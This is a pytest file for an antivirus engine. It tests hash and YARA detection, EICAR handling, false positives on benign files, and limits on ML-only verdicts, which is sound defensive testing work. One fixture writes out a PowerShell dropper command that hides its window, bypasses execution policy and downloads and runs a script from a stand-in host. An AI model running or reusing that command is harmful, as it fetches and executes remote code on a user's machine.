"""Tests for multi-layer malware detection, EICAR validation, false-positive checks, and ML safety."""

import os
from pathlib import Path

from aegis_engine.config import AegisConfig, RuntimePaths
from aegis_engine.database import AegisDatabase
from aegis_engine.models import EvidenceItem, RiskCategory
from aegis_engine.scanners.orchestrator import classify_verdict
from aegis_engine.sentinel.agent import AegisSentinel

# Constructed dynamically so source file itself is not flagged by external AV
EICAR_STRING = (
    "X5O!P%@AP[4\\PZX54(P^)7CC)7}$"
    "EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
)


def _make_sentinel(tmp_path: Path, auto_quarantine: bool = False) -> AegisSentinel:
    os.environ["AEGIS_HEADLESS"] = "1"
    paths = RuntimePaths(data_dir=tmp_path / "aegis_data")
    paths.ensure_directories()
    cfg = AegisConfig()
    cfg.protection.autonomous_quarantine_confirmed = auto_quarantine
    cfg.protection.notifications_enabled = False
    db = AegisDatabase(paths.db_path)
    return AegisSentinel(paths=paths, config=cfg, db=db)


AEGIS_TEST_MARKER = "AEGIS-AV-" + "HARMLESS-TEST-MARKER-V1"


def test_confirmed_threat_detected_by_hash_and_yara(tmp_path: Path):
    sentinel = _make_sentinel(tmp_path, auto_quarantine=False)
    try:
        # 1. End-to-end on-disk scan of AEGIS harmless test marker (not intercepted by host third-party AV)
        marker_file = tmp_path / "aegis_selftest.bin"
        marker_file.write_text(AEGIS_TEST_MARKER, encoding="ascii")

        verdict = sentinel.scanner.scan_file(marker_file)
        assert verdict.category == RiskCategory.CONFIRMED_MALICIOUS
        assert verdict.deterministic_confirmed is True
        assert verdict.risk_score >= 90
        sources = {e.source for e in verdict.evidence}
        assert "hash_db" in sources
        assert "yara" in sources

        # 2. Verify EICAR signature detection in HashScanner (handles hosts where third-party AV blocks on-disk EICAR)
        from aegis_engine.crypto_utils import sha256_bytes
        from aegis_engine.scanners.base import ScanContext

        eicar_bytes = EICAR_STRING.encode("ascii")
        ctx = ScanContext(
            file_path=tmp_path / "eicar_in_memory.com",
            file_size=len(eicar_bytes),
            sha256=sha256_bytes(eicar_bytes),
            extension=".com",
            head_bytes=eicar_bytes,
        )
        hash_res = sentinel.hash_scanner.scan(ctx)
        assert hash_res.deterministic_confirmed is True
        assert hash_res.threat_name == "EICAR-Test-File"
    finally:
        sentinel.db.close()


def test_suspicious_powershell_script_detected(tmp_path: Path):
    sentinel = _make_sentinel(tmp_path, auto_quarantine=False)
    try:
        ps_file = tmp_path / "dropper_test.ps1"
        ps_file.write_text(
            "powershell -WindowStyle Hidden -ExecutionPolicy Bypass -Command "
            "\"IEX((New-Object Net.WebClient).DownloadString('http://malware-test.aegis-local.invalid/p.ps1'))\"\n",
            encoding="utf-8",
        )
        verdict = sentinel.scanner.scan_file(ps_file)
        assert verdict.category in (RiskCategory.SUSPICIOUS, RiskCategory.HIGH_RISK)
        assert verdict.risk_score >= 55
        assert verdict.deterministic_confirmed is False
    finally:
        sentinel.db.close()


def test_benign_files_and_legitimate_windows_binary_are_clean(tmp_path: Path):
    sentinel = _make_sentinel(tmp_path, auto_quarantine=False)
    try:
        benign_txt = tmp_path / "notes.txt"
        benign_txt.write_text("Quarterly budget notes and meeting agenda.\n", encoding="utf-8")
        v_txt = sentinel.scanner.scan_file(benign_txt)
        assert v_txt.category == RiskCategory.CLEAN

        benign_ps = tmp_path / "hello.ps1"
        benign_ps.write_text("Write-Host 'Hello from AEGIS benign test'\nGet-Date\n", encoding="utf-8")
        v_ps = sentinel.scanner.scan_file(benign_ps)
        assert v_ps.category == RiskCategory.CLEAN

        notepad = Path(r"C:\Windows\System32\notepad.exe")
        if notepad.exists():
            v_np = sentinel.scanner.scan_file(notepad)
            assert v_np.category in (RiskCategory.CLEAN, RiskCategory.INFORMATIONAL)
            assert v_np.deterministic_confirmed is False
    finally:
        sentinel.db.close()


def test_ml_alone_never_produces_confirmed_malicious():
    ml_only = [
        EvidenceItem(
            source="ml_classifier",
            rule_id="ml_pe_high_probability",
            description="Advisory ML score",
            severity_points=95,
            confidence=0.99,
        )
    ]
    verdict = classify_verdict(
        file_path="C:\\test\\sample.exe",
        sha256="a" * 64,
        evidence=ml_only,
        threat_name="ML.Anomaly",
        deterministic_confirmed=True,  # even if erroneously flagged, non-ML evidence is empty
        metadata={},
    )
    assert verdict.category != RiskCategory.CONFIRMED_MALICIOUS
    assert verdict.deterministic_confirmed is False
